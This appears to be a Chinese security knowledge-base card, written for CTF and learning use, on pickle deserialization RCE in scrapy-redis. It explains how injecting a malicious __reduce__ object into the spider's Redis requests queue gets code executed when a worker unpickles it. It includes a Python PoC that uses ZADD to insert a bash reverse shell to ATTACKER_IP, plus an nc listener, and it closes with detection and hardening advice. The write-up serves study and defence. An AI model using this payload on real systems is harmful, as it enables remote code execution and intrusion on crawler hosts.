---
id: web-python-deserialization-scrapy-redis-requests-zset-pickle-rce
title: scrapy-redis 调度队列 pickle 注入：向 spider:requests zset 写入 __reduce__ 恶意对象，爬虫取出即反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: scrapy-redis-requests-zset-pickle-injection
tags:
- python
- pickle
- deserialization
- scrapy
- scrapy-redis
- redis
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V974
  verified_at: '2026-11-20T21:12:04+08:00'
  notes: 已对照原文核对：scrapy-redis 以 pickle 序列化 Request 存入 <spider>:requests zset、worker 取出 pickle.loads；__reduce__ 返回 os.system、pickle.dumps 后 ZADD 注入、爬虫消费回连 shell，与原文脚本及图片03-08一致（Scrapy 2.4.0、空 KEYS、nc 9999、macOS uid=501(su) 回连）；key 结构 start_urls/requests/items/dupefilter 与原文一致。路径 web/python/deserialization 合法；卡内无来源标注、原文链接、署名或文章 ID 等元数据。未验证点：未实际执行 PoC。
url: /docs/web/python/deserialization/web-python-deserialization-scrapy-redis-requests-zset-pickle-rce/
draft: false
kb_aliases:
- scrapy-redis 反序列化
- scrapy-redis pickle RCE
- Redis 请求队列注入
- spider:requests zadd
- 分布式爬虫 pickle
- easy_scrapy
---

## 一句话结论

scrapy-redis 的分布式调度器把 `Request` 对象用 pickle 序列化后存放在 Redis 的 `<spider>:requests` zset 中，worker 取出队列元素时直接 `pickle.loads`；只要能写入这个 Redis 队列（未授权/弱口令/网络可达/共享实例），向 zset 塞入一个 `__reduce__` 返回 `os.system` 的恶意对象，爬虫进程在反序列化时就会执行命令，取得爬虫用户权限的 shell。

## 原理

- **队列里存的是可执行序列化数据**：scrapy-redis 用 Redis 承担调度队列，默认队列实现把每个待爬 `Request` 对象 pickle 序列化后 `ZADD` 进 `<spider>:requests`（zset，score 为优先级）；worker 从队列弹出元素后执行 `pickle.loads` 还原成 `Request` 再调度。pickle 是允许在反序列化时调用任意可调用对象的格式，因此该队列等价于一个"反序列化入口"。
- **已知写权限即代码执行**：Python 的 `pickle` 在还原对象时会调用 `__reduce__` 返回的 `(callable, args)`。攻击者构造对象让 `__reduce__` 返回 `(os.system, ('bash -c ...',))`，`pickle.dumps` 后写入队列，worker 反序列化即执行命令。
- **为什么 Redis 可写**：分布式爬虫的 Redis 常被部署为跨主机共享；未授权访问、弱口令、口令泄漏、同网段可直连、或经 SSRF/gopher 写入都会让攻击者获得 `ZADD` 能力。本例环境 Redis 仅用 `requirepass 123456`，攻击机直接连接写入。
- **key 结构**：`<name>:start_urls`（list，字符串 URL）、`<name>:requests`（zset，pickle 序列化的 Request，反序列化 sink）、`<name>:items`（list，JSON 字符串）、`<name>:dupefilter`（set，URL 哈希）；其中只有 requests 队列进入 pickle 反序列化。
- **危害**：命令在 spider 进程上下文执行，常为部署用户（案例为普通用户 `su`），可进一步读配置、横向到 Redis/数据库。

## 触发条件

- 目标使用 scrapy-redis，且调度队列采用默认 pickle 序列化（未替换为 JSON/自定义安全队列）。
- 攻击者能连接并写入该 Redis（无鉴权、弱口令、口令泄漏、SSRF/gopher 可达或共享实例）。
- spider/worker 正在运行并持续从 `<name>:requests` 取任务。
- 攻击者知道或能枚举 spider 名（即 Redis key 前缀，常用项目名/爬虫名）。

## 利用步骤

1. 识别 scrapy-redis：目标暴露 Redis 或爬虫相关端口；`KEYS *`/`SCAN` 看到 `*:start_urls`、`*:requests`、`*:items`、`*:dupefilter` 等键；`TYPE <name>:requests` 为 zset。
2. 连接 Redis（必要时用泄漏/弱口令认证），确认对 `<name>:requests` 有写权限。
3. 构造恶意对象：类实现 `__reduce__` 返回 `(os.system, (command,))`，`command` 为反弹 shell 或下载执行；`pickle.dumps` 成字节串。
4. `ZADD <name>:requests {payload: score}` 写入（score 可为 1 等任意值，代表优先级）。
5. 运行中的 worker 弹出该元素并 `pickle.loads`，命令以爬虫进程权限执行；在攻击机监听端口接收 shell。
6. 清理：删除注入的 zset 成员，按需清理落地文件。

## PoC

```python
import os, pickle, redis

class Exp:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/9999 0>&1'"
        return (os.system, (cmd,))

r = redis.Redis(host="TARGET_REDIS", port=6379, password="PASSWORD")
payload = pickle.dumps(Exp())
r.zadd("mypeople:requests", {payload: 1})   # key 前缀换成目标的 spider 名
```

攻击机 `nc -lvnp 9999` 监听，worker 取队列后即回连；本卡案例中 spider 运行在 macOS，回连 shell 的 uid 为普通用户。

## 变体与关联

- **其他 Redis 队列反序列化**：任何把 Redis 中作业/缓存数据用 pickle 还原的组件（自研任务队列、旧版 Celery 配置、缓存用户对象）在 Redis 可写时同样可注入；本卡的核心是"Redis 可写 + pickle.loads"两个条件同时成立。
- **写入方式变体**：直连 Redis、经 SSRF/gopher 构造 RESP 写入、复用泄漏的 Redis 口令；也可篡改已有队列元素而非新增。
- **key 变体**：spider 名可从 `*:start_urls`/`*:dupefilter` 反推；`SCHEDULER_PERSIST=True` 时队列持久化，注入的 payload 可长期生效。
- 关联：[[web-python-deserialization-redis-userinfo-cache-pickle-login-rce]]（Redis 缓存 pickle）、[[web-python-deserialization-django-redis-session-gopher-pickle-rce]]（经 gopher 写 Redis 的 pickle 会话）、[[web-python-framework-flask-avatar-url-file-read-redis-crlf-pickle-root-rpc]]。
- 边界：目标将队列序列化替换为 JSON、Redis 仅本机绑定且有强口令、spider 不消费该 key 时失效。

## 检测与防御

- **Redis 加固**：绑定 127.0.0.1/内网、启用强口令与 ACL、禁止公网暴露；对共享 Redis 做网络分段与最小权限（只允许爬虫网段写调度 key）。
- **序列化安全**：将调度队列序列化改为 JSON/受限格式或自定义队列类，不信任 Redis 中的任何字节；升级/审计 scrapy-redis 配置，确认默认 pickle 行为是否被显式替换。
- **检测**：`ZADD <name>:requests` 来自非 spider 主机；Redis 未授权访问/暴力破解；spider 进程异常派生 shell（bash/sh/nc/curl）或外连；`KEYSPACE` 中出现异常大或非 Request 结构的 zset 成员。
- **隔离**：爬虫以低权限专用账户运行，限制其读配置/凭据与横向访问；容器化并限制出网。
